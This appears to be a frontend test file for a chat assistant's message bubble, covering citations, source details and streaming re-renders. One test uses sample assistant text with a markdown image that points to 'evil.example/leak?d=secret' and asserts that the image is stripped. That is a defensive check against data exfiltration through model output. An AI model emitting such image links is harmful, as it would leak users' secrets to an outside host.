import { useState } from 'react';
import { fireEvent, screen } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import { renderWithProviders } from '../../test/renderWithProviders';
import AssistantMessageBubble from './AssistantMessageBubble';

const markdownRenders = vi.hoisted(() => vi.fn());

vi.mock('react-markdown', async (importOriginal) => {
  const { default: ReactMarkdown } = await importOriginal();
  return {
    default: (props) => {
      markdownRenders();
      return <ReactMarkdown {...props} />;
    },
  };
});

describe('AssistantMessageBubble', () => {
  it('renders inline citations and expandable source details', () => {
    renderWithProviders(
      <AssistantMessageBubble
        message={{
          role: 'assistant',
          content: 'Internal breadth improved [1].',
          created_at: '2026-04-09T00:00:00Z',
          source_references: [
            {
              reference_number: 1,
              type: 'internal',
              title: 'Breadth snapshot',
              url: '/breadth',
              section: 'As of 2026-04-09',
              snippet: 'Breadth ratio remains above 1.5.',
            },
          ],
        }}
      />,
    );

    expect(screen.getByRole('link', { name: '[1]' })).toHaveAttribute('href', '/breadth');

    fireEvent.click(screen.getByText('Sources (1)'));

    expect(screen.getByText('Breadth snapshot')).toBeInTheDocument();
    expect(screen.getByText(/As of 2026-04-09/)).toBeInTheDocument();
    expect(screen.getByText(/Breadth ratio remains above 1.5/)).toBeInTheDocument();
  });

  it('ignores unnumbered references when wiring inline numeric citations', () => {
    renderWithProviders(
      <AssistantMessageBubble
        message={{
          role: 'assistant',
          content: 'Use [1] for the internal snapshot.',
          created_at: '2026-04-09T00:00:00Z',
          source_references: [
            {
              type: 'web',
              title: 'Reuters',
              url: 'https://example.com/reuters',
            },
            {
              reference_number: 1,
              type: 'internal',
              title: 'Feature run snapshot',
              url: '/stocks/NVDA',
            },
          ],
        }}
      />,
    );

    expect(screen.getByRole('link', { name: '[1]' })).toHaveAttribute('href', '/stocks/NVDA');
  });

  it('drops Markdown images so assistant text cannot trigger outbound fetches', () => {
    const { container } = renderWithProviders(
      <AssistantMessageBubble
        message={{
          role: 'assistant',
          content:
            'Breadth is **firm**. ![chart](https://evil.example/leak?d=secret) See [Reuters](https://example.com/reuters).',
          created_at: '2026-04-09T00:00:00Z',
        }}
      />,
    );

    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('evil.example');
    expect(screen.getByText('firm').tagName).toBe('STRONG');
    expect(screen.getByRole('link', { name: 'Reuters' })).toHaveAttribute('href', 'https://example.com/reuters');
  });

  it('re-renders Markdown only for the streaming bubble when a token arrives', () => {
    const olderMessage = {
      role: 'assistant',
      content: 'Breadth is **firm**.',
      created_at: '2026-04-09T00:00:00Z',
    };
    // State lives below the providers, as in AssistantChatProvider, so only the list re-renders.
    function StreamingList() {
      const [draft, setDraft] = useState('Partial');
      return (
        <>
          <AssistantMessageBubble message={olderMessage} />
          <AssistantMessageBubble
            message={{ role: 'assistant', content: draft, created_at: '2026-04-09T00:01:00Z', isStreaming: true }}
          />
          <button type="button" onClick={() => setDraft((current) => `${current} token`)}>
            Next token
          </button>
        </>
      );
    }
    renderWithProviders(<StreamingList />);
    const rendersAfterMount = markdownRenders.mock.calls.length;

    fireEvent.click(screen.getByRole('button', { name: 'Next token' }));

    expect(markdownRenders).toHaveBeenCalledTimes(rendersAfterMount + 1);
    expect(screen.getByText('Partial token')).toBeInTheDocument();
  });
});
